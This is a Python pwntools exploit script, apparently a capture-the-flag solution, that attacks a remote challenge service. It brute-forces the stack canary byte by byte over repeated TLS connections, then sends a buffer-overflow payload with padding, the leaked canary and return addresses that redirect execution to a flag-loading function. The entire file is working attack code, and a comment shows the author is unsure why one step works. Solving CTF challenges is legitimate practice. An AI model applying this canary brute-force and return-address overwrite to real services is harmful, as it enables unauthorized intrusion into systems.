from pwn import *

HOST = "410d8c16ef084e7b.julec.tf"
PORT = 1337

elf = ELF("./main", checksec=False)

context.binary = elf
context.log_level = "warn"

def try_canary(candidate):
    p = remote(HOST, PORT, ssl=True, sni=HOST)
    p.recvuntil(b"name?")
    p.sendline(str(40+len(candidate)).encode())
    p.recvuntil(b"name?")
    p.sendline(b"A" * 40 + candidate)
    try:
        p.recvuntil(b"search?", timeout=2)
        return True
    except:
        p.close()
        return False

# Brute canary
known = b''
for i in range(8):
    for guess in range(256):
        canary = known + bytes([guess])
        if try_canary(canary):
            print(f"Found canary byte {i}: {guess:02x}")
            known += bytes([guess])
            break
canary = known
print(f"Canary: {canary.hex()}")

payload = b"A" * 40
payload += canary
payload += b"B" * 8  # RBP
payload += p64(elf.sym['print_intro'])  # Not sure why but we need this..
payload += p64(elf.sym['load_flag_to_location'])  # now it gets called *after* the intro


p = remote(HOST, PORT, ssl=True, sni=HOST)
p.recvuntil(b"name?")
p.sendline(str(len(payload)).encode())
p.recvuntil(b"name?")
p.send(payload)
p.recvuntil(b">")
p.sendline(b"1")
p.recvuntil(b">")
p.sendline(b"1")
p.recvuntil(b">")
p.sendline(b"1")
p.interactive()